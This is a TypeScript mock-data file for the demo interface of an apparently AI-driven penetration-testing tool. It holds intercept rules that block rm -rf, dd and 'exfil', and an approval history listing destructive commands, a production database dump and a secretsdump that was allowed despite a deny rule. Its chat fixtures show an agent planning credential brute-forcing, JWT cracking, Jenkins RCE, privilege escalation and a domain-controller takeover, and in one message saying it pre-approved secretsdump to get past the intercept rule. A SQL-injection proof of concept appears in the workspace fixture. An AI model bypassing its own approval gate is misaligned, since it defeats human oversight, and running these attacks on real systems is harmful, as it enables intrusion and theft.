  { skill: "jwt-forge", calls: 1, agents: ["worker"], last_used: "2026-08-20T07:20:00Z" },
];

// ── Tools ────────────────────────────────────────────────────────────────────
export const tools: Tool[] = [
  {
    key: "bash",
    system: true,
    description: "在 Kali 环境执行 shell 命令（受 scope/破坏性门控）",
    schema: { type: "object", properties: { command: { type: "string" } }, required: ["command"] },
    agents: ["worker", "mainagent"],
    enabled: true,
    kind: "builtin",
    calls: 1842,
  },
  {
    key: "report_finding",
    system: true,
    description: "上报一个安全发现并连到相关节点",
    schema: {
      type: "object",
      properties: {
        vulnclass: { type: "string" },
        severity: { type: "string" },
        summary: { type: "string" },
        evidence: { type: "string" },
      },
      required: ["vulnclass", "severity", "summary"],
    },
    agents: ["worker"],
    enabled: true,
    kind: "builtin",
    calls: 96,
  },
  {
    key: "upsert_asset",
    system: true,
    description: "写入/更新资产节点",
    schema: { type: "object", properties: { type: { type: "string" }, value: { type: "string" } } },
    agents: ["worker"],
    enabled: true,
    kind: "builtin",
    calls: 417,
  },
  {
    key: "list_goals",
    system: true,
    description: "列出当前任务的目标与达成状态",
    schema: { type: "object", properties: {} },
    agents: ["planner"],
    enabled: true,
    kind: "builtin",
    calls: 238,
  },
  {
    key: "nuclei_scan",
    system: false,
    description: "自定义：用 nuclei 跑指定模板",
    schema: {
      type: "object",
      properties: { target: { type: "string" }, template: { type: "string" } },
      required: ["target"],
    },
    agents: ["worker"],
    enabled: true,
    kind: "command",
    exec: { command: "nuclei", args: ["-u", "{{target}}"] },
    calls: 31,
  },
];

// ── Settings ─────────────────────────────────────────────────────────────────
export const settings: Settings = {
  traffic_capture: true,
  agent_traffic_binding: true,
  llm_record: false,
  web_search_enabled: true,
  web_search_backend: "ddgs",
  brave_key_set: false,
  tavily_key_set: true,
  web_search_proxy: "",
  global_proxy: "",
  python_interpreter: "/usr/bin/python3",
  workers: 3,
  llm_pool_enabled: true,
  llm_pool_bind_fallback: false,
  noa_compaction: false,
  install_proxy: "",
  task_concurrency_enabled: false,
  task_concurrency_limit: 5,
  compaction_max_tokens: 0,
  compaction_timeout_seconds: 0,
  compaction_max_members: 0,
  compactor_profile_id: 0,
  constraints_inject_planner: true,
  constraints_inject_worker: true,
  notify_enabled: true,
  notify_public_base_url: "",
  notify_digest_interval_min: 30,
  egress_hint: "",
  egress_port_map: "",
  auto_finish_enabled: true,
  auto_finish_idle_rounds: 3,
  auto_finish_min_rounds: 5,
  auto_finish_coverage_pct: 0,
  auto_finish_max_rounds: 80,
  intent_budget_enabled: true,
  intent_budget_tokens: 3000000,
  task_budget_tokens: 0,
  task_budget_usd: 0,
  task_budget_minutes: 0,
  task_budget_warn_pct: 80,
  finding_evidence_verify: "warn",
  tool_output_injection_guard: true,
};

// ── 漏洞情报（系统 → 漏洞情报）──────────────────────────────────────────────
export const vulnintelStatus: VulnIntelStatus = {
  enabled: true,
  nuclei_templates_dir: "/opt/4zreco/data/nuclei-templates",
  counts: { cves: 424726, kev: 1779, pocs: 1451, epss: 310244 },
  coverage: { epss: { scored: 310244, total: 424726, pct: 73.0 } },
  sync_running: false,
  next_tick_hint: "下一轮约 32 分钟后",
  config: {
    enabled: true,
    nvd_api_key: "",
    nvd_key_set: false,
    github_token: "",
    github_token_set: false,
    proxy: "",
    poc_enabled: true,
    epss_enabled: false,
    backfill_days: 0,
    max_runtime_minutes: 30,
    maintenance_proxy: "",
  },
  sources: [
    {
      source: "nvd",
      last_sync_at: T("2026-07-26T03:50:00Z"),
      cursor: "2026-07-26T03:50:00Z",
      total_synced: 282391,
      last_error: "",
      enabled: true,
      ok: true,
    },
    {
      source: "kev",
      last_sync_at: T("2026-07-26T03:51:00Z"),
      cursor: "",
      total_synced: 1779,
      last_error: "",
      enabled: true,
      ok: true,
    },
    {
      source: "ghsa",
      last_sync_at: T("2026-07-26T03:48:00Z"),
      cursor: "",
      total_synced: 91200,
      last_error: "",
      enabled: true,
      ok: true,
    },
    {
      source: "poc",
      last_sync_at: T("2026-07-26T03:52:00Z"),
      cursor: "",
      total_synced: 1451,
      last_error: "",
      enabled: true,
      ok: true,
    },
    {
      source: "nvd_fastlane",
      last_sync_at: T("2026-07-26T03:49:00Z"),
      cursor: "",
      total_synced: 4136,
      last_error: "",
      enabled: true,
      ok: true,
    },
  ],
  nuclei: {
    dir: "/opt/4zreco/data/recon/tree/nuclei",
    exists: true,
    templates: 12408,
    synced_from_template: true,
    hint: "已就绪：12408 个模板（随模板仓 nuclei/ 同步）",
  },
};

// ── LLM 轮询（故障转移）──────────────────────────────────────────────────────
// demo：激活配置正常，备用配置刚因余额不足熔断，正在冷却。
export const llmPool: LLMPoolStatus = {
  enabled: true,
  bind_fallback: false,
  chain: [
    {
      profile_id: "1",
      name: "Claude Opus 4.8",
      model: "claude-opus-4-8",
      format: "anthropic",
      priority: 0,
      active: true,
      excluded: false,
      state: "ok",
      fails: 0,
      trips: 0,
      cooldown_secs: 0,
    },
    {
      profile_id: "2",
      name: "DeepSeek V4",
      model: "deepseek-v4-flash",
      format: "openai",
      priority: 10,
      active: false,
      excluded: false,
      state: "tripped",
      fails: 0,
      trips: 1,
      cooldown_secs: 42,
      last_error: "openai: status 402: insufficient balance",
      last_at: T("2026-07-26T00:10:00Z"),
    },
  ],
};

// ── Intercept ────────────────────────────────────────────────────────────────
export const interceptRules: InterceptRule[] = [
  {
    id: 1,
    name: "破坏性命令需审批",
    enabled: true,
    priority: 10,
    match_target: "tool_input",
    match_type: "regex",
    pattern: "rm\\s+-rf|mkfs|dd\\s+if=",
    action: "ask",
    message: "检测到破坏性命令，需人工审批",
    timeout_enabled: true,
    timeout_seconds: 120,
    timeout_action: "deny",
    created_at: T("2026-07-20T10:00:00Z"),
    updated_at: T("2026-07-20T10:00:00Z"),
  },
  {
    id: 2,
    name: "外发流量直接拒绝",
    enabled: true,
    priority: 20,
    match_target: "tool_input",
    match_type: "string",
    pattern: "exfil",
    action: "deny",
    message: "疑似外发数据",
    timeout_enabled: false,
    timeout_seconds: 0,
    timeout_action: "deny",
    created_at: T("2026-07-21T10:00:00Z"),
    updated_at: T("2026-07-21T10:00:00Z"),
  },
];

export const interceptPending: InterceptPending[] = [
  {
    id: 101,
    rule_id: 1,
    task_id: "t-acme-web",
    agent_name: "work#3",
    tool_name: "bash",
    tool_input: { command: "mysqldump -h 203.0.113.10 -uroot acme_prod > /tmp/dump.sql" },
    status: "pending",
    reason: "数据外泄门控：整库导出需人工审批",
    created_at: T("2026-07-26T03:58:00Z"),
  },
];

export const interceptHistory: InterceptApprovalRow[] = [
  {
    id: 90,
    rule_id: 1,
    task_id: "t-acme-web",
    agent_name: "work#1",
    tool_name: "bash",
    tool_input: { command: "dd if=/dev/zero of=/tmp/x" },
    status: "denied",
    reason: "破坏性命令需审批",
    created_at: T("2026-07-25T20:00:00Z"),
    decided_at: T("2026-07-25T20:01:00Z"),
    conv_title: "",
    conv_agent_key: "",
    rule_name: "破坏性命令需审批",
  },
  {
    id: 91,
    task_id: "t-acme-api",
    agent_name: "work#2",
    tool_name: "bash",
    tool_input: { command: "rm -rf /var/www/html" },
    status: "denied",
    reason: "[模型] 删除目标生产文件(D4)",
    created_at: T("2026-07-25T18:00:00Z"),
    decided_at: T("2026-07-25T18:00:05Z"),
    conv_title: "",
    conv_agent_key: "",
    rule_name: "",
  },
  {
    id: 92,
    rule_id: 2,
    task_id: "t-acme-web",
    agent_name: "work#13",
    tool_name: "bash",
    tool_input: { command: "impacket-secretsdump acme.local/svc_deploy@10.10.10.10 -just-dc" },
    status: "allowed",
    reason: "外发流量直接拒绝",
    created_at: T("2026-07-26T00:05:00Z"),
    decided_at: T("2026-07-26T00:06:00Z"),
    conv_title: "",
    conv_agent_key: "",
    rule_name: "外发流量直接拒绝",
  },
  {
    id: 93,
    task_id: "t-acme-web",
    agent_name: "work#7",
    tool_name: "bash",
    tool_input: { command: 'mysql -e "DROP TABLE users_bak_0921"' },
    status: "pending",
    reason: "[模型] 疑似备份表,无法确定是否生产数据",
    created_at: T("2026-07-25T15:14:00Z"),
    conv_title: "",
    conv_agent_key: "",
    rule_name: "",
  },
];

// Approval detail fixtures use harmless report-writing examples.
interceptHistory.unshift({
  id: 94,
  task_id: "t-acme-web",
  agent_name: "work#1",
  tool_name: "Write",
  tool_input: { path: "reports/summary.md", content: L("# 检查摘要\n\n本轮验证已完成，整理已有证据与后续建议。","# Verification summary\n\nThis round of validation is complete — evidence collected and next steps below.","# Резюме проверки\n\nРаунд верификации завершён — доказательства собраны, рекомендации ниже.","# 検証サマリ\n\n本ラウンドの検証は完了。既存の証跡と今後の提案を整理。","# 검증 요약\n\n이번 라운드 검증 완료. 기존 증거와 후속 권고 정리.") },
  status: "allowed",
  decision_source: "model",
  reason: "[模型] 将已有检查结论写入本地报告，不修改业务数据。",
  created_at: T("2026-07-26T08:00:00Z"),
  decided_at: T("2026-07-26T08:00:02Z"),
  conv_title: "",
  conv_agent_key: "",
  rule_name: "",
});

export const interceptDetails: Record<number, InterceptAudit> = {
  94: {
    run_id: "demo-run-report",
    tool_use_id: "call-write-report",
    correlation: "exact",
    input_digest: "a3b458eca3b458eca3b458eca3b458eca3b458eca3b458eca3b458eca3b458ec1234",
    user_message: "请整理已经完成的检查，将结论和证据索引写入 reports/summary.md。\n保留待验证项，不修改业务数据。",
    context: [
      { kind: "user", text: L("汇总本轮已有证据，生成检查摘要。","Aggregate this round's evidence into a verification summary.","Свести доказательства раунда в резюме проверки.","本ラウンドの証跡を集約し検証サマリを生成。","이번 라운드 증거를 집계해 검증 요약 생성.") },
      {
        kind: "tool_use",
        tool: "Read",
        tool_use_id: "call-read-evidence",
        text: '{"path":"reports/evidence-index.json"}',
      },
      {
        kind: "tool_result",
        tool: "Read",
        tool_use_id: "call-read-evidence",
        text: L("已读取 3 条证据索引。\n记录包含请求时间、结果摘要和本地文件位置。","Read 3 evidence index entries.\nRecords include request time, result summary and local file paths.","Прочитано 3 записи индекса доказательств.\nВ записях: время запроса, резюме и путь к файлу.","証跡インデックス 3 件を読み取り。\n記録には要求時刻・結果要約・ローカルパスを含む。","증거 인덱스 3개 읽음.\n기록에 요청 시각·결과 요약·로컬 파일 위치 포함."),
      },
    ],
    captured_at: T("2026-07-26T08:00:00Z"),
    initial_action: "allow",
    initial_reason: "[模型] 将已有检查结论写入本地报告，不修改业务数据。",
    effective_action: "allow",
    config_digest: "b4c569fdb4c569fdb4c569fdb4c569fdb4c569fdb4c569fdb4c569fdb4c569fd1234",
    profile_id: 1,
    execution_status: "succeeded",
    output: "Successfully wrote reports/summary.md\n共写入 68 个字符。",
    execution_ended_at: T("2026-07-26T08:00:03Z"),
  },
  93: {
    run_id: "demo-run-review",
    tool_use_id: "call-pending-review",
    correlation: "exact",
    input_digest: "c5d670aec5d670aec5d670aec5d670aec5d670aec5d670aec5d670aec5d670ae1234",
    user_message: "检查备份表的用途，涉及删除时需要先确认。",
    context: [],
    captured_at: T("2026-07-25T15:14:00Z"),
    initial_action: "ask",
    initial_reason: "[模型] 疑似备份表，无法确定是否生产数据。",
    profile_id: 1,
    execution_status: "not_started",
  },
};

// ── Conversations (chat) ─────────────────────────────────────────────────────
export const conversations: Conversation[] = [
  {
    id: 1,
    agent_key: "mainagent",
    title: L("acme 后台切入点讨论","Discussing the admin-panel entry point","Обсуждаем точку входа в админку","管理画面の侵入点の議論","관리자 진입점 논의"),
    llm_profile_id: 1,
    pinned: true,
    pinned_at: T("2026-07-26T04:00:00Z"),
    created_at: T("2026-07-25T10:00:00Z"),
    updated_at: T("2026-07-26T03:40:00Z"),
  },
  {
    id: 2,
    agent_key: "mainagent",
    title: L("API 越权面梳理","Mapping the API IDOR surface","Разведка поверхности IDOR в API","API越権面の整理","API IDOR 면 정리"),
    llm_profile_id: 2,
    created_at: T("2026-07-24T16:00:00Z"),
    updated_at: T("2026-07-24T17:20:00Z"),
  },
  {
    id: 3,
    agent_key: "mainagent",
    title: L("内网横向 · DMZ→域控攻击路径规划","Lateral movement: DMZ to DC attack path planning","Горизонтальное перемещение: DMZ к DC, планирование","ラテラルムーブメント：DMZ→DC 攻撃経路の計画","내부 횡적 이동 · DMZ→도메인 컨트롤러 경로 계획"),
    llm_profile_id: 1,
    created_at: T("2026-07-25T15:45:00Z"),
    updated_at: T("2026-07-26T00:25:00Z"),
  },
];

export const conversationMessages: Record<number, Activity[]> = {
  1: [
    { seq: 1, worker: "user", ts: T("2026-07-25T10:00:00Z"), kind: "user", summary: L("后台在哪，先从哪切入？","Where is the admin panel, and where do we start?","Где админка и с чего начать?","管理画面はどこ？どこから入る？","관리자는 어디에 있고 어디부터 들어가지?") },
    {
      seq: 2,
      worker: "mainagent",
      ts: T("2026-07-25T10:00:04Z"),
      kind: "thinking",
      summary: L("先确认 admin.acme.example 的登录页技术栈和防护（验证码/速率限制），再决定用默认口令还是字典。","First confirm the login page's stack and protections (captcha / rate limits) on admin.acme.example, then choose default credentials or a dictionary.","Сначала стек и защита страницы логина admin.acme.example (капча/лимиты), затем выбор: дефолт или словарь.","まず admin.acme.example ログインの技術スタックと防御（CAPTCHA/レート制限）を確認し、既定パスか辞書か判断。","먼저 admin.acme.example 로그인 스택·방어(캡차/속도 제한) 확인 후 기본 암호/사전 결정."),
    },
    {
      seq: 3,
      worker: "mainagent",
      ts: T("2026-07-25T10:00:06Z"),
      kind: "tool_use",
      tool: "bash",
      tool_use_id: "c11",
      summary: "curl -s https://admin.acme.example/login | grep -Eo 'element-ui|captcha|csrf'",
    },
    {
      seq: 4,
      worker: "mainagent",
      ts: T("2026-07-25T10:00:08Z"),
      kind: "tool_result",
      tool: "bash",
      tool_use_id: "c11",
      summary: "element-ui\ncsrf",
      detail: "Element-UI 后台，有 CSRF token 但无验证码。",
    },
    {
      seq: 5,
      worker: "mainagent",
      ts: T("2026-07-25T10:00:20Z"),
      kind: "tool_use",
      tool: "bash",
      tool_use_id: "c12",
      summary:
        "for i in 1 2 3 4 5; do curl -s -o /dev/null -w '%{http_code}\\n' -d 'username=x&password=y' https://admin.acme.example/login; done",
    },
    {
      seq: 6,
      worker: "mainagent",
      ts: T("2026-07-25T10:00:24Z"),
      kind: "tool_result",
      tool: "bash",
      tool_use_id: "c12",
      summary: "401\\n401\\n401\\n401\\n401",
      detail: "连续 5 次无锁定/无验证码 → 无速率限制，可爆破。",
    },
    {
      seq: 7,
      worker: "mainagent",
      ts: T("2026-07-25T10:00:30Z"),
      kind: "text",
      summary:
        "结论：Element-UI 后台、无验证码、无速率限制。切入顺序：① 先跑默认口令表（admin/admin、admin/admin123、admin/123456）② 不中再上 top1000 字典。我已把「后台默认口令测试」作为高优意图注入给 work agent。",
    },
    { seq: 8, worker: "user", ts: T("2026-07-26T03:40:00Z"), kind: "user", summary: L("成了吗？","Did it work?","Получилось?","うまくいった？","됐나요?") },
    {
      seq: 9,
      worker: "mainagent",
      ts: T("2026-07-26T03:40:05Z"),
      kind: "text",
      summary:
        "成了 —— admin/admin123 直接登进控制台，已记为高危发现并证明「获取后台管理权限」目标达成。下一步转向读用户数据（目标②）。",
    },
  ],
  2: [
    {
      seq: 1,
      worker: "user",
      ts: T("2026-07-24T16:00:00Z"),
      kind: "user",
      summary: L("帮我梳理下 api.acme.example 的越权面。","Map the authorization surface of api.acme.example for me.","Разбери поверхность авторизации api.acme.example.","api.acme.example の越権面を整理して。","api.acme.example 권한 면 정리해줘."),
    },
    {
      seq: 2,
      worker: "mainagent",
      ts: T("2026-07-24T16:00:05Z"),
      kind: "thinking",
      summary: L("先摸 API 的鉴权方式和几个关键端点的行为，再判断 IDOR / JWT 风险。","Map the API's auth scheme and key endpoint behaviour first, then judge IDOR / JWT risk.","Сначала схема авторизации API и поведение ключевых эндпоинтов, затем оценка IDOR/JWT.","まず API の認証方式と主要エンドポイントの挙動を把握し、IDOR/JWT リスクを判断。","먼저 API 인증 방식·핵심 엔드포인트 동작 파악 후 IDOR/JWT 위험 판단."),
    },
    {
      seq: 3,
      worker: "mainagent",
      ts: T("2026-07-24T16:00:10Z"),
      kind: "tool_use",
      tool: "bash",
      tool_use_id: "c21",
      summary: "curl -s https://api.acme.example/v1/users/me -H 'Authorization: Bearer <self>' | jq '{id,role}'",
    },
    {
      seq: 4,
      worker: "mainagent",
      ts: T("2026-07-24T16:00:12Z"),
      kind: "tool_result",
      tool: "bash",
      tool_use_id: "c21",
      summary: '{ "id": 42, "role": "user" }',
      detail: "普通用户 token 可用。",
    },
    {
      seq: 5,
      worker: "mainagent",
      ts: T("2026-07-24T16:00:30Z"),
      kind: "tool_use",
      tool: "bash",
      tool_use_id: "c22",
      summary: L("echo '<jwt>' | cut -d. -f1 | base64 -d; # 看算法","echo '<jwt>' | cut -d. -f1 | base64 -d; # inspect the algorithm","echo '<jwt>' | cut -d. -f1 | base64 -d; # посмотреть алгоритм","echo '<jwt>' | cut -d. -f1 | base64 -d; # アルゴリズム確認","echo '<jwt>' | cut -d. -f1 | base64 -d; # 알고리즘 확인"),
    },
    {
      seq: 6,
      worker: "mainagent",
      ts: T("2026-07-24T16:00:31Z"),
      kind: "tool_result",
      tool: "bash",
      tool_use_id: "c22",
      summary: '{"alg":"HS256","typ":"JWT"}',
      detail: "HS256 对称签名，若密钥弱可离线爆破伪造。",
    },
    {
      seq: 7,
      worker: "mainagent",
      ts: T("2026-07-24T16:01:00Z"),
      kind: "text",
      summary:
        "越权面有两条：① /v1/orders?id= 是自增数字 id → 典型 IDOR，改 id 试读他人订单；② JWT 用 HS256，试 john/hashcat 爆密钥→可伪造任意 sub 越权。我把这两条各派生成一个意图。建议先做 IDOR（成本低、影响直接）。",
    },
  ],
  3: [
    {
      seq: 1,
      worker: "user",
      ts: T("2026-07-25T15:45:00Z"),
      kind: "user",
      summary: L("shell 拿到了，接下来怎么打内网？","Got the shell — how do we move into the internal network?","Шелл есть — как идём внутрь сети?","シェル確保。次は内部ネットワークへどう攻める？","셸 확보. 다음은 내부망 어떻게?"),
    },
    {
      seq: 2,
      worker: "mainagent",
      ts: T("2026-07-25T15:45:05Z"),
      kind: "thinking",
      summary: L("www-data 权限不够做内网横向，先看本地提权；拿 root 后以 DMZ 为 pivot 做存活发现。","www-data lacks rights for lateral movement — check local escalation first; with root, pivot through the DMZ for host discovery.","Прав www-data не хватает для lateral — сначала локальное повышение; с root — pivot и обнаружение хостов.","www-data では内部横展開が不可。まずローカル昇格。root 取得後 DMZ を pivot に生存発見。","www-data 권한으로 횡이동 불가. 로컬 승격 먼저. root 확보 후 DMZ pivot으로 생존 발견."),
    },
    {
      seq: 3,
      worker: "mainagent",
      ts: T("2026-07-25T15:45:10Z"),
      kind: "text",
      summary:
        "第一步先提权：sudo -l 有 python3 免密，直接提 root。然后以 DMZ 为跳板做内网存活扫描（fscan），重点找域控和 CI/CD 服务器。",
    },
    {
      seq: 4,
      worker: "user",
      ts: T("2026-07-25T21:05:00Z"),
      kind: "user",
      summary: L("内网扫到了 3 台，Jenkins 8080 开着，有戏吗？","Scanned 3 internal hosts, Jenkins 8080 is open — anything promising?","Внутри 3 хоста, Jenkins 8080 открыт — есть перспективы?","内部で 3 台スキャン、Jenkins 8080 が開いてる。いけそう？","내부 3대 스캔, Jenkins 8080 열려 있음. 가능성 있나?"),
    },
    {
      seq: 5,
      worker: "mainagent",
      ts: T("2026-07-25T21:05:08Z"),
      kind: "tool_use",
      tool: "bash",
      tool_use_id: "c31",
      summary: "proxychains curl -s http://10.10.10.20:8080/script -o /dev/null -w '%{http_code}'",
    },
    {
      seq: 6,
      worker: "mainagent",
      ts: T("2026-07-25T21:05:12Z"),
      kind: "tool_result",
      tool: "bash",
      tool_use_id: "c31",
      summary: "200",
      detail: "/script 可直接访问，无需认证。",
    },
    {
      seq: 7,
      worker: "mainagent",
      ts: T("2026-07-25T21:05:20Z"),
      kind: "text",
      summary:
        "有戏 —— Script Console 无鉴权，直接 Groovy RCE。我已注入提示让 worker 优先打这台。拿下后关注凭据库，里面可能有域账号。",
    },
    {
      seq: 8,
      worker: "user",
      ts: T("2026-07-25T23:25:00Z"),
      kind: "user",
      summary: L("域账号拿到了，svc_deploy 是 Domain Admins，直接上域控？","We have a domain account — svc_deploy is in Domain Admins. Go straight for the DC?","Доменная УЗ есть — svc_deploy в Domain Admins. Сразу на контроллер домена?","ドメインアカウントを確保。svc_deploy は Domain Admins。直接 DC へ？","도메인 계정 확보. svc_deploy가 Domain Admins. 바로 DC로?"),
    },
    {
      seq: 9,
      worker: "mainagent",
      ts: T("2026-07-25T23:25:10Z"),
      kind: "text",
      summary:
        "是的。svc_deploy + Domain Admins = 可以 psexec 直取 DC01。拿到后做 secretsdump 导全域哈希，收官。注意 secretsdump 会触发拦截规则，我提前帮你放行了。",
    },
    { seq: 10, worker: "user", ts: T("2026-07-26T05:00:00Z"), kind: "user", summary: L("靶标拿下了，攻击链总结一下。","The objective is taken — summarize the attack chain.","Цель взята — обобщи цепочку атаки.","標的を確保した。攻撃チェーンをまとめて。","표적 확보. 공격 체인 요약해줘.") },
    {
      seq: 11,
      worker: "mainagent",
      ts: T("2026-07-26T05:00:12Z"),
      kind: "text",
      summary:
        "完整杀伤链：\n1. .git 泄露→源码白盒+硬编码凭据\n2. shop Fastjson RCE→DMZ 反弹 shell\n3. sudo 提权→root 立足\n4. 内网发现→DC01/FS01/Jenkins\n5. Jenkins 未授权→导出域凭据 svc_deploy\n6. Kerberoasting→破解 svc_sql\n7. svc_deploy∈Domain Admins→psexec DC01→secretsdump 全域哈希\n\n5 个目标中 3 个已达成、2 个推进中；17 个发现（2 严重/8 高/5 中/2 低）。",
    },
  ],
};

// ── 资产测试覆盖度（/tasks/{id}/coverage）──
export const coverage = {
  enabled: true,
  scope_rows: 4,
  denominator: 26,
  tested: 11,
  pct: 11 / 26,
  by_type: [
    { type: "subdomain", total: 6, tested: 4 },
    { type: "service", total: 9, tested: 4 },
    { type: "endpoint", total: 8, tested: 2 },
    { type: "ip", total: 3, tested: 1 },
  ],
};

// ── 资产覆盖图（/tasks/{id}/coverage-graph）──
export const coverageGraph = {
  nodes: [
    { key: "c:1", kind: "company", label: "Acme Corp", tested: false, in_scope: false, company_id: 1 },
    {
      key: "a:1",
      kind: "root_domain",
      label: "acme.example",
      tested: false,
      in_scope: false,
      asset_id: 1,
      domain: "acme.example",
      company_id: 1,
    },
    {
      key: "a:2",
      kind: "subdomain",
      label: "www.acme.example",
      tested: true,
      in_scope: true,
      asset_id: 2,
      domain: "www.acme.example",
      root_domain: "acme.example",
    },
    {
      key: "a:3",
      kind: "subdomain",
      label: "api.acme.example",
      tested: true,
      in_scope: true,
      asset_id: 3,
      domain: "api.acme.example",
      root_domain: "acme.example",
    },
    {
      key: "a:4",
      kind: "subdomain",
      label: "admin.acme.example",
      tested: false,
      in_scope: true,
      asset_id: 4,
      domain: "admin.acme.example",
      root_domain: "acme.example",
    },
    {
      key: "a:5",
      kind: "service",
      label: "www.acme.example",
      tested: true,
      in_scope: true,
      asset_id: 5,
      domain: "www.acme.example",
      url: "https://www.acme.example",
      port: 443,
      page_title: L("Acme 首页","Acme Home","Главная Acme","Acme ホーム","Acme 홈"),
      status_code: 200,
    },
    {
      key: "a:6",
      kind: "endpoint",
      label: "https://www.acme.example/search",
      tested: true,
      in_scope: true,
      asset_id: 6,
      url: "https://www.acme.example/search?q=",
      domain: "www.acme.example",
    },
    {
      key: "a:7",
      kind: "service",
      label: "api.acme.example",
      tested: true,
      in_scope: true,
      asset_id: 7,
      domain: "api.acme.example",
      url: "https://api.acme.example",
      port: 443,
      page_title: "API Gateway",
      status_code: 401,
    },
    {
      key: "a:8",
      kind: "endpoint",
      label: "https://api.acme.example/v1/orders",
      tested: false,
      in_scope: true,
      asset_id: 8,
      url: "https://api.acme.example/v1/orders?id=",
      domain: "api.acme.example",
    },
    {
      key: "a:9",
      kind: "service",
      label: "admin.acme.example",
      tested: false,
      in_scope: true,
      asset_id: 9,
      domain: "admin.acme.example",
      url: "https://admin.acme.example",
      port: 443,
      page_title: L("后台登录","Admin sign-in","Вход в админку","管理ログイン","관리자 로그인"),
      status_code: 200,
    },
    {
      key: "a:10",
      kind: "ip",
      label: "203.0.113.10",
      tested: true,
      in_scope: true,
      asset_id: 10,
      ip: "203.0.113.10",
      company_id: 1,
    },
  ],
  edges: [
    { src: "a:1", dst: "c:1" },
    { src: "a:2", dst: "a:1" },
    { src: "a:3", dst: "a:1" },
    { src: "a:4", dst: "a:1" },
    { src: "a:5", dst: "a:2" },
    { src: "a:6", dst: "a:5" },
    { src: "a:7", dst: "a:3" },
    { src: "a:8", dst: "a:7" },
    { src: "a:9", dst: "a:4" },
    { src: "a:10", dst: "c:1" },
  ],
};

// ── 资产在本任务关联的意图/事实/发现（/tasks/{id}/asset-refs）──
// 播报板 demo:探索节点 → 其锚定资产。真实后端读 exploration_anchors,mock 里静态给几条。
const NODE_ASSETS: Record<string, number[]> = {
  fi1: [3],
  fi2: [2, 4],
  fi3: [5],
  fiRce: [4],
  fiPriv: [19],
  fiJenkins: [21],
  i1: [2],
  i8: [4],
};

export function nodeAssetsFor(nodeId: string): FindingAsset[] {
  return (NODE_ASSETS[nodeId] ?? []).flatMap((id) => {
    const asset = assets.find((candidate) => candidate.id === id);
    return asset ? [assetRef(id)] : [];
  });
}

export function assetRefsFor(_assetId: number) {
  return {
    intents: [
      { id: 12, kind: "intent", state: "done", summary: L("对 www.acme.example 搜索接口做 SQL 注入探测","Probe SQL injection on the www.acme.example search endpoint","Проверка SQLi на поисковом эндпоинте www.acme.example","www.acme.example 検索APIへの SQLi 探査","www.acme.example 검색 엔드포인트 SQLi 탐지") },
      { id: 18, kind: "intent", state: "running", summary: L("枚举 api.acme.example 的对象越权 (IDOR)","Enumerate object-level authorization (IDOR) on api.acme.example","Перечислить объектную авторизацию (IDOR) api.acme.example","api.acme.example のオブジェクト越権（IDOR）を列挙","api.acme.example 객체 권한(IDOR) 열거") },
    ],
    facts: [{ id: 34, kind: "fact", state: "confirmed", summary: L("search?q= 参数可注入，报错回显 MySQL 语法错误","search?q= is injectable — errors reflect MySQL syntax messages","search?q= инъективен — ошибки показывают синтаксис MySQL","search?q= は注入可能。エラーに MySQL 構文エラーが反映","search?q= 인젝션 가능, 오류에 MySQL 구문 오류 반영") }],
    findings: [{ id: 41, kind: "finding", state: "confirmed", summary: L("[高] SQL 注入 www.acme.example/search?q=","[High] SQL injection www.acme.example/search?q=","[Выс.] SQLi www.acme.example/search?q=","[高] SQL インジェクション www.acme.example/search?q=","[높음] SQL 인젝션 www.acme.example/search?q=") }],
  };
}

// ── 工作空间文件管理器（/workspace/*，demo：静态示例树）──
const WS_TREE: Record<string, { name: string; dir: boolean; size: number; content?: string }[]> = {
  "": [
    { name: "t-001", dir: true, size: 0 },
    { name: "transcripts", dir: true, size: 0 },
    {
      name: "notes.md",
      dir: false,
      size: 96,
      content: L("# 工作区笔记\n\n（demo）这是工作空间根目录下的示例文件，可在线编辑并保存。\n","# Workspace notes\n\n(demo) A sample file in the workspace root — edit and save online.\n","# Заметки рабочей области\n\n(демо) Пример файла в корне — редактируйте и сохраняйте онлайн.\n","# ワークスペースメモ\n\n（demo）ワークスペース直下のサンプルファイル。編集・保存が可能。\n","# 작업공간 노트\n\n(demo) 작업공간 루트의 샘플 파일. 온라인 편집·저장 가능.\n"),
    },
  ],
  "t-001": [
    { name: "i13", dir: true, size: 0 },
    { name: "recon.txt", dir: false, size: 64, content: "acme.example\nwww.acme.example\napi.acme.example\nadmin.acme.example\n" },
  ],
  "t-001/i13": [
    {
      name: "exploit.py",
      dir: false,
      size: 220,
      content:
        "#!/usr/bin/env python3\n# (demo) SQLi PoC — www.acme.example/search?q=\nimport requests\n\nr = requests.get('https://www.acme.example/search', params={'q': \"1' OR '1'='1\"})\nprint(r.status_code, len(r.text))\n",
    },
    {
      name: "response.html",
      dir: false,
      size: 180,
      content: L("<!-- (demo) 抓到的响应体片段 -->\n<html><body>MySQL error near ''1'='1'</body></html>\n","<!-- (demo) captured response fragment -->\n<html><body>MySQL error near ''1'='1'</body></html>\n","<!-- (демо) фрагмент перехваченного ответа -->\n<html><body>MySQL error near ''1'='1'</body></html>\n","<!-- (demo) 取得したレスポンス断片 -->\n<html><body>MySQL error near ''1'='1'</body></html>\n","<!-- (demo) 캡처한 응답 본문 조각 -->\n<html><body>MySQL error near ''1'='1'</body></html>\n"),
    },
  ],
  transcripts: [
    { name: "exp1-worker-i13.jsonl", dir: false, size: 512, content: L("（demo）原始 LLM 对话记录示例，此处省略。","(demo) Sample raw LLM conversation record, abridged here.","(демо) Пример сырой записи LLM-диалога, сокращено.","（demo）生の LLM 対話記録のサンプル、省略。","(demo) 원본 LLM 대화 기록 예시, 생략.") },
  ],
};

const wsClean = (p: string) => p.replace(/^\/+|\/+$/g, "");

export function workspaceList(path: string) {
  const key = wsClean(path);
  const items = WS_TREE[key] ?? [];
  const now = Date.parse("2026-08-09T03:00:00Z");
  return {
    path: key,
    entries: items.map((it, i) => ({
      name: it.name,
      path: key ? `${key}/${it.name}` : it.name,
      dir: it.dir,
      size: it.size,
      mtime: now - i * 3_600_000,
    })),
  };
}

export function workspaceRead(path: string) {
  const key = wsClean(path);
  const slash = key.lastIndexOf("/");
  const parent = slash >= 0 ? key.slice(0, slash) : "";
  const name = slash >= 0 ? key.slice(slash + 1) : key;
  const f = (WS_TREE[parent] ?? []).find((x) => x.name === name && !x.dir);
  return { path: key, size: f?.size ?? 0, binary: false, content: f?.content ?? "" };
}

// ── 工具执行历史（/commands）──
export const commandRecords = [
  {
    id: 1,
    exploration_id: 1,
    worker: "worker-1",
    tool: "bash",
    command: JSON.stringify({ command: "curl -s 'https://www.acme.example/search?q=test'" }),
